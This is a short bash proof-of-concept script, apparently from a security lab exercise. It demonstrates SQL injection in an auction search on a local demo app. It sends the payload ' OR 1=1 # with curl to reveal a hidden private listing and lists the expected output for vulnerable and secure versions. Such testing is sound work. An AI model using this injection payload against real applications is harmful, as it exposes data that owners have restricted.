#!/usr/bin/env bash
# PoC #1 - SQL Injection in the auction search (Branch_B).
#
# Normal search only returns PUBLIC auctions. The vulnerable query glues the
# search term straight into the SQL text, so the payload below comments out the
# rest of the WHERE clause and reveals the hidden PRIVATE_DEMO_01 listing.
#
# No login is required. Run against the local demo only.
#
# Usage:  bash poc1_sqli_search.sh            (defaults to http://127.0.0.1:5000)
#         BASE=http://127.0.0.1:5000 bash poc1_sqli_search.sh

set -euo pipefail
BASE="${BASE:-http://127.0.0.1:5000}"

echo "== Baseline: normal search 'PRIVATE' (hidden item must NOT appear) =="
curl -s --get "$BASE/auctions" --data-urlencode "q=PRIVATE" \
    | grep -oE 'data-auction-id="[0-9]+"|PRIVATE_DEMO_01' | sort -u || true
echo

echo "== Attack: payload  ' OR 1=1 #  (hidden PRIVATE_DEMO_01 leaks) =="
curl -s --get "$BASE/auctions" --data-urlencode "q=' OR 1=1 #" \
    | grep -oE 'data-auction-id="[0-9]+"|PRIVATE_DEMO_01' | sort -u || true
echo

echo "Expected on VULNERABLE: the attack lists data-auction-id=\"103\" and PRIVATE_DEMO_01."
echo "Expected on SECURE:     the attack returns no auctions; 103 stays hidden."
